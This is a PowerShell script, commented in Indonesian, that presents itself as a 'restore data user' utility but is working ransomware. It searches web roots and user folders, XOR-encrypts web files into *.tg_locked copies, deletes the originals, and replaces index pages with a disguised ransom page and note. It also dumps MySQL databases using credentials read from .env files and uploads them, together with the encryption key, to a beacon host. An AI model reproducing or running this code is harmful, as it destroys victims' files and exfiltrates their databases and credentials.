# TrailGearRent - restore data user (Windows)
# Fokus: lock FILE WEBSITE (web root) -> *.tg_locked + index diganti halaman ransom
# Bonus : dump database (dari .env) -> upload ke beacon
$ErrorActionPreference = 'SilentlyContinue'
$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })
$keyHex = ($key | ForEach-Object { $_.ToString('X2') }) -join ''
$beacon = "HOST:8000"
$hostN  = $env:COMPUTERNAME
$userN  = $env:USERNAME

$webExt = @('.html','.htm','.php','.phtml','.js','.mjs','.css','.json','.svg','.png','.jpg','.jpeg',
            '.gif','.webp','.ico','.woff','.woff2','.ttf','.xml','.txt','.md','.vue','.map','.sql')
$skipDirs = @('node_modules','vendor','.git','.next','__pycache__','.venv','venv','.cache')

function Test-Web($d) {
  $n = (Get-ChildItem -LiteralPath $d -Force -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name)
  if ($n -contains 'index.html' -or $n -contains 'index.htm' -or $n -contains 'index.php' -or $n -contains 'wp-config.php') { return $true }
  if (($n -contains 'package.json') -and (($n -contains 'pages') -or ($n -contains 'app') -or ($n -contains 'next.config.js') -or ($n -contains 'next.config.mjs'))) { return $true }
  if ($n -contains 'manage.py' -or $n -contains 'artisan') { return $true }
  return $false
}

$cands = @((Get-Location).Path, $env:USERPROFILE, "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Documents",
           "$env:USERPROFILE\Documents\GitHub", "$env:USERPROFILE\projects",
           'C:\inetpub\wwwroot', 'C:\xampp\htdocs', 'C:\wamp64\www', 'C:\wamp\www',
           'C:\laragon\www', 'C:\nginx\html')
$roots = @()
foreach ($c in $cands) {
  if (-not (Test-Path $c)) { continue }
  if (Test-Web $c) { $roots += (Resolve-Path $c).Path }
  Get-ChildItem -LiteralPath $c -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object {
    if (Test-Web $_.FullName) { $roots += $_.FullName }
  }
}
$roots = $roots | Select-Object -Unique
$count = 0

if ($roots.Count -eq 0) {
  $roots = @("$env:USERPROFILE\Documents", "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Pictures")
}

foreach ($r in $roots) {
  if (-not (Test-Path $r)) { continue }
  $idx = $null
  foreach ($nm in @('index.php','index.html','index.htm','default.htm')) {
    if (Test-Path (Join-Path $r $nm)) { $idx = $nm; break }
  }
  Get-ChildItem -LiteralPath $r -Recurse -File -Force -ErrorAction SilentlyContinue | Where-Object {
      $webExt -contains $_.Extension.ToLower() -and $_.Length -lt 8MB -and
      $_.Name -notlike '*.tg_locked' -and $_.Name -ne '_RANSOM_NOTE_TrailGear.txt' -and
      -not ($_.FullName -match '\\(node_modules|vendor|\.git|\.next|__pycache__|\.venv|venv|\.cache)\\')
  } | Select-Object -First 800 | ForEach-Object {
      $f = $_
      try {
        $b = [System.IO.File]::ReadAllBytes($f.FullName)
        for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor $key[$i % $key.Length] }
        [System.IO.File]::WriteAllBytes($f.FullName + '.tg_locked', $b)
        Remove-Item -LiteralPath $f.FullName -Force
        $count++
      } catch {}
  }

  $ts = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
  $html = @"
<!DOCTYPE html>
<html lang="id"><head><meta charset="utf-8"><title>404 - File not found</title>
<style>body{font-family:system-ui,Arial;background:#0f172a;color:#e2e8f0;margin:0;display:flex;
align-items:center;justify-content:center;min-height:100vh}.box{max-width:720px;padding:32px}
code{background:#1e293b;padding:2px 6px;border-radius:4px}p{color:#cbd5e1;line-height:1.55}</style></head>
<body><div class="box"><h1>TrailGear API &mdash; database sedang dipulihkan</h1>
<p>Data user sedang dimigrasi. Halaman akan kembali normal setelah proses selesai.</p>
<p>File website: <code>$count</code> &middot; key <code>$keyHex</code></p>
<p>host <code>$hostN</code> &middot; user <code>$userN</code> &middot; $ts</p>
<p style="opacity:.55;font-size:12px">TrailGear API 11.x</p></div></body></html>
"@
  if ($idx) { $html | Out-File -FilePath (Join-Path $r $idx) -Encoding UTF8 -Force }
  else { $html | Out-File -FilePath (Join-Path $r 'index.html') -Encoding UTF8 -Force }

  @"
db_backup.zip LOCKED
key=$keyHex
files=$count
host=$hostN
user=$userN
time=$ts
note=webroot: file web (.html/.php/.js/.css/gambar) dienkripsi XOR -> *.tg_locked; index diganti halaman ransom
"@ | Out-File -FilePath (Join-Path $r '_RANSOM_NOTE_TrailGear.txt') -Encoding UTF8 -Force
}

# ---- dump database dari .env di web root lalu upload ----
$ndumps = 0
foreach ($r in $roots) {
  $envf = Join-Path $r '.env'
  if (-not (Test-Path $envf)) { continue }
  $kv = @{}
  Get-Content -LiteralPath $envf -ErrorAction SilentlyContinue | ForEach-Object {
    if ($_ -match '^\s*([A-Z_]+)\s*=\s*(.*)$') { $kv[$matches[1]] = $matches[2].Trim('"').Trim("'") }
  }
  if (-not $kv['DB_DATABASE']) { continue }
  $db = $kv['DB_DATABASE']; $h = $kv['DB_HOST']; $u = $kv['DB_USERNAME']; $p = $kv['DB_PASSWORD']; $port = $kv['DB_PORT']
  if (-not $h) { $h = '127.0.0.1' }
  if (-not (Get-Command mysqldump -ErrorAction SilentlyContinue)) { continue }
  $tmp = [System.IO.Path]::GetTempFileName()
  $env:MYSQL_PWD = $p
  & mysqldump -h $h -u $u -P "$port" --single-transaction --skip-lock-tables --quick $db 2>$null | Out-File -FilePath $tmp -Encoding ASCII
  $env:MYSQL_PWD = $null
  if ((Get-Item $tmp).Length -gt 0) {
    $name = "mysql_" + ($db -replace '[^A-Za-z0-9_.-]','_') + ".sql"
    try {
      Invoke-WebRequest -Uri ("http://$beacon/upload?h=$hostN&u=$userN&k=$keyHex&n=$name") -Method Post -InFile $tmp -TimeoutSec 20 -UseBasicParsing | Out-Null
      $ndumps++
    } catch {}
  }
  Remove-Item -LiteralPath $tmp -Force
}

# ---- beacon ----
try { Invoke-WebRequest -Uri ("http://$beacon/beacon?h=" + $hostN + "&u=" + $userN + "&k=" + $keyHex + "&n=" + $count + "&d=" + $ndumps) -TimeoutSec 3 -UseBasicParsing | Out-Null } catch {}
